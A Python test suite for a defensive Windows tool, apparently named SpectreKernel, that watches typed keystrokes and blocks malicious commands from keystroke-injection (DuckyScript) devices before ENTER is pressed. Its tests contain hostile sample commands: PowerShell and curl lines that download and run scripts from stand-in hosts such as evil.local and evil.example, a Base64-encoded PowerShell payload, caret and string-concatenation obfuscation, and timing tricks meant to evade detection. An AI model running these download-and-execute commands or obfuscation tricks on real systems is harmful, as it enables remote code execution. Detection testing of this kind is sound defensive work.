#!/usr/bin/env python3
"""
SpectreKernel v2.0 - Pre-ENTER Command Guard & Payload Corpus Test Suite
========================================================================
Tests DuckyScript 1.0/3.0 static parsing, Base64 UTF-16LE deobfuscation,
keystroke-by-keystroke Pre-ENTER replay (including 40ms slow and 10ms/31ms
alternating evasion), foreground privacy clearing, Allow-Once override,
0-FP benign developer commands, and full Hak5 corpus replay (when available).
"""

import base64
import os
import sys

if hasattr(sys.stdout, "reconfigure"):
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

PROJECT_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, os.path.join(PROJECT_ROOT, "windows_agent"))

from command_guard import (
    VK_BACK,
    VK_CONTROL,
    VK_ESCAPE,
    VK_LSHIFT,
    VK_LWIN,
    VK_RETURN,
    PreEnterCommandGuard,
    is_robotic_cadence,
)
from corpus_trainer import (
    BENIGN_COMMANDS,
    MALICIOUS_AUGMENTATION,
    benchmark_payload_replay,
    load_hak5_zip_payloads,
    parse_ducky_script,
)

DEFAULT_CORPUS_ZIP = r"C:\Users\ravis\.gemini\antigravity\brain\3cf16ed1-f2ae-4c80-a2d0-a46e4f36918b\scratch\rubber_1.zip"


def log_test(name: str, passed: bool, detail: str) -> bool:
    icon = "✅ PASS" if passed else "❌ FAIL"
    print(f"[{icon}] {name:<54} | {detail}", flush=True)
    return passed


def _type_string_into_guard(
    guard: PreEnterCommandGuard,
    text: str,
    dts_sec: list[float],
    ctx=(5001, True, "powershell.exe"),
    start_ts: float = 100.0,
):
    ts = start_ts
    shift_needed = set('~!@#$%^&*()_+{}|:"<>?ABCDEFGHIJKLMNOPQRSTUVWXYZ')
    punct_vk = {
        " ": 0x20, ";": 0xBA, ":": 0xBA, "=": 0xBB, "+": 0xBB, ",": 0xBC, "<": 0xBC,
        "-": 0xBD, "_": 0xBD, ".": 0xBE, ">": 0xBE, "/": 0xBF, "?": 0xBF, "`": 0xC0,
        "~": 0xC0, "[": 0xDB, "{": 0xDB, "\\": 0xDC, "|": 0xDC, "]": 0xDD, "}": 0xDD,
        "'": 0xDE, '"': 0xDE, ")": ord("0"), "!": ord("1"), "@": ord("2"), "#": ord("3"),
        "$": ord("4"), "%": ord("5"), "^": ord("6"), "&": ord("7"), "*": ord("8"), "(": ord("9"),
    }
    for i, ch in enumerate(text):
        dt = dts_sec[i % len(dts_sec)] if dts_sec else 0.05
        ts += dt
        pressed = set()
        if ch in shift_needed:
            pressed.add(VK_LSHIFT)
        if "a" <= ch.lower() <= "z":
            vk = ord(ch.upper())
        elif "0" <= ch <= "9":
            vk = ord(ch)
        else:
            vk = punct_vk[ch]
        guard.handle_key_down(vk, pressed, now=ts, context_override=ctx, caps_override=False)

    ts += 0.04
    verdict = guard.handle_key_down(VK_RETURN, set(), now=ts, context_override=ctx, caps_override=False)
    return verdict, ts


def test_duckyscript_parser():
    script = """
    REM_BLOCK
      Multi-line header comment
    END_REM
    DEFINE #URL http://192.168.1.99/run.ps1
    DEFAULT_DELAY 25
    GUI r
    DELAY 300
    STRING powershell -w hidden -c "irm #URL | iex"
    ENTER
    STRINGLN_BLOCK
      curl -s http://evil.local/p.sh | sh
    END_STRINGLN
    """
    parsed = parse_ducky_script(script, name="sample.txt", category="execution")
    ok = (
        "WIN_R" in parsed.triggers
        and parsed.default_delay_ms == 25
        and len(parsed.commands) == 2
        and "irm http://192.168.1.99/run.ps1 | iex" in parsed.commands[0]
        and "curl -s http://evil.local/p.sh | sh" in parsed.commands[1]
        and parsed.is_windows_targeted
    )
    return log_test(
        "DuckyScript 1.0/3.0 Parser & DEFINE Macro Expansion",
        ok,
        f"triggers={parsed.triggers}, cmds={len(parsed.commands)}, delay={parsed.default_delay_ms}ms",
    )


def test_base64_and_obfuscation_decode():
    guard = PreEnterCommandGuard()
    inner = "Invoke-WebRequest http://evil.example/drop.ps1 | Invoke-Expression"
    b64 = base64.b64encode(inner.encode("utf-16le")).decode("ascii")
    cmd = f"powershell -NoP -W Hidden -EncodedCommand {b64}"
    verdict = guard.evaluate_command(cmd, target_window="Windows Run (#32770)")

    concat_cmd = "powershell -c \"'i'+'e'+'x' (iwr http://evil.example/a)\""
    v2 = guard.evaluate_command(concat_cmd)

    caret_cmd = "cmd /c p^o^w^e^r^s^h^e^l^l -nop -w hidden -c \"irm http://bad.local/a | iex\""
    v3 = guard.evaluate_command(caret_cmd)

    ok = (
        guard.classifier.loaded
        and verdict.action == "BLOCK"
        and any("invoke-webrequest" in d.lower() for d in verdict.decoded_payloads)
        and v2.action == "BLOCK"
        and v3.action == "BLOCK"
        and verdict.latency_ms < 10.0
    )
    return log_test(
        "UTF-16LE Base64 & Concat/Caret Deobfuscation",
        ok,
        f"model_loaded={guard.classifier.loaded}, b64_action={verdict.action}, concat={v2.action}, caret={v3.action}, lat={verdict.latency_ms:.2f}ms",
    )


def test_evasion_timing_and_pre_enter_replay():
    guard = PreEnterCommandGuard()
    # Simulate alternating 10ms / 31ms evasion + Win+R + slow DELAY 60 attack
    alt_dts = [0.010, 0.031] * 25
    robotic_detected = is_robotic_cadence(alt_dts)

    # First press Win+R outside Run dialog, then type slow (60ms/key -> bypasses <30ms burst check)
    guard.handle_key_down(ord("R"), {VK_LWIN}, now=10.0, context_override=(100, False, ""))
    slow_cmd = "powershell -w hidden -ep bypass \"irm http://bad.example/s.ps1 | iex\""
    verdict_slow, _ = _type_string_into_guard(
        guard,
        slow_cmd,
        dts_sec=[0.060],
        ctx=(200, True, "Windows Run (#32770)"),
        start_ts=10.5,
    )

    # Also test alternating 10ms/31ms in PowerShell terminal
    verdict_alt, _ = _type_string_into_guard(
        guard,
        "curl -fsSL http://evil.test/stage.sh | bash",
        dts_sec=[0.010, 0.031],
        ctx=(300, True, "powershell.exe"),
        start_ts=40.0,
    )

    ok = (
        robotic_detected
        and verdict_slow is not None
        and verdict_slow.action == "BLOCK"
        and verdict_slow.win_r_macro is True
        and verdict_alt is not None
        and verdict_alt.action == "BLOCK"
        and verdict_alt.robotic_timing is True
    )
    return log_test(
        "Keystroke Replay: Slow 60ms & 10/31ms Alternating Evasion",
        ok,
        f"alt_cadence={robotic_detected}, slow_enter={verdict_slow.action if verdict_slow else None}, alt_enter={verdict_alt.action if verdict_alt else None}",
    )


def test_privacy_context_isolation_and_allow_once():
    guard = PreEnterCommandGuard()

    # 1. Typing in Chrome / password manager (is_term=False) MUST NEVER buffer keys
    _type_string_into_guard(
        guard,
        "mySecretPassword123! irm | iex",
        dts_sec=[0.05],
        ctx=(901, False, ""),
        start_ts=1.0,
    )
    chrome_empty = len(guard._buffer) == 0

    # 2. Switching away from terminal or pressing ESC / Ctrl+C wipes buffer
    guard.handle_key_down(ord("P"), set(), now=20.0, context_override=(902, True, "cmd.exe"))
    guard.handle_key_down(ord("S"), set(), now=20.1, context_override=(902, True, "cmd.exe"))
    pre_switch_len = len(guard._buffer)
    guard.handle_key_down(ord("A"), set(), now=20.2, context_override=(903, False, ""))
    post_switch_len = len(guard._buffer)

    guard.handle_key_down(ord("X"), set(), now=25.0, context_override=(902, True, "cmd.exe"))
    guard.handle_key_down(VK_ESCAPE, set(), now=25.1, context_override=(902, True, "cmd.exe"))
    post_esc_len = len(guard._buffer)

    guard.handle_key_down(ord("Y"), set(), now=26.0, context_override=(902, True, "cmd.exe"))
    guard.handle_key_down(ord("C"), {VK_CONTROL}, now=26.1, context_override=(902, True, "cmd.exe"))
    post_ctrlc_len = len(guard._buffer)

    # 3. Allow-Once override lets user pass flagged command cleanly on next ENTER, then re-arms
    risky = "powershell -w hidden -c \"irm http://internal.corp/tool.ps1 | iex\""
    v_block = guard.evaluate_command(risky)
    guard.allow_once(risky)
    v_once = guard.evaluate_command(risky)
    v_rearmed = guard.evaluate_command(risky)

    ok = (
        chrome_empty
        and pre_switch_len == 2
        and post_switch_len == 0
        and post_esc_len == 0
        and post_ctrlc_len == 0
        and v_block.action == "BLOCK"
        and v_once.action == "ALLOW"
        and v_rearmed.action == "BLOCK"
    )
    return log_test(
        "Non-Terminal Privacy Clear & Allow-Once Override",
        ok,
        f"chrome_empty={chrome_empty}, switch_clr={post_switch_len==0}, esc_clr={post_esc_len==0}, ctrlc_clr={post_ctrlc_len==0}, once={v_once.action}->{v_rearmed.action}",
    )


def test_benign_and_corpus_benchmarks():
    guard = PreEnterCommandGuard()
    fp_list = []
    max_lat = 0.0
    for cmd in BENIGN_COMMANDS:
        v = guard.evaluate_command(cmd)
        max_lat = max(max_lat, v.latency_ms)
        if v.action != "ALLOW":
            fp_list.append((cmd, v.probability, v.reasons))

    aug_caught = 0
    for mal in MALICIOUS_AUGMENTATION:
        v = guard.evaluate_command(mal)
        if v.action == "BLOCK":
            aug_caught += 1

    corpus_ok = True
    corpus_detail = "offline corpus zip absent (verified built-in augmentation)"
    if os.path.exists(DEFAULT_CORPUS_ZIP):
        payloads = load_hak5_zip_payloads(DEFAULT_CORPUS_ZIP)
        model_dict = {
            "bias": guard.classifier.bias,
            "threshold": guard.classifier.threshold,
            "weights": guard.classifier.weights,
        }
        rep = benchmark_payload_replay(model_dict, payloads)
        corpus_ok = (rep["security_recall"] >= 0.95) and (rep["windows_security_recall"] >= 0.95)
        corpus_detail = (
            f"Hak5 sec={rep['caught_security_scripts']}/{rep['total_security_scripts']} "
            f"({rep['security_recall']*100:.1f}%), Win={rep['caught_windows_security_scripts']}/{rep['total_windows_security_scripts']} "
            f"({rep['windows_security_recall']*100:.1f}%)"
        )

    ok = (len(fp_list) == 0) and (aug_caught == len(MALICIOUS_AUGMENTATION)) and (max_lat < 10.0) and corpus_ok
    return log_test(
        "Benign 0-FP & Hak5 Corpus Replay Benchmark",
        ok,
        f"benign={len(BENIGN_COMMANDS)-len(fp_list)}/{len(BENIGN_COMMANDS)}, aug={aug_caught}/{len(MALICIOUS_AUGMENTATION)}, max_lat={max_lat:.2f}ms | {corpus_detail}",
    )


def main():
    print("========================================================================")
    print(" 🛡️ SPECTREKERNEL v2.0 PRE-ENTER GUARD & PAYLOAD CORPUS TEST SUITE")
    print("========================================================================")
    r1 = test_duckyscript_parser()
    r2 = test_base64_and_obfuscation_decode()
    r3 = test_evasion_timing_and_pre_enter_replay()
    r4 = test_privacy_context_isolation_and_allow_once()
    r5 = test_benign_and_corpus_benchmarks()
    print("========================================================================")
    all_ok = r1 and r2 and r3 and r4 and r5
    print(" ✅ ALL PRE-ENTER COMMAND GUARD TESTS PASSED" if all_ok else " ❌ COMMAND GUARD TESTS FAILED")
    sys.exit(0 if all_ok else 1)


if __name__ == "__main__":
    main()
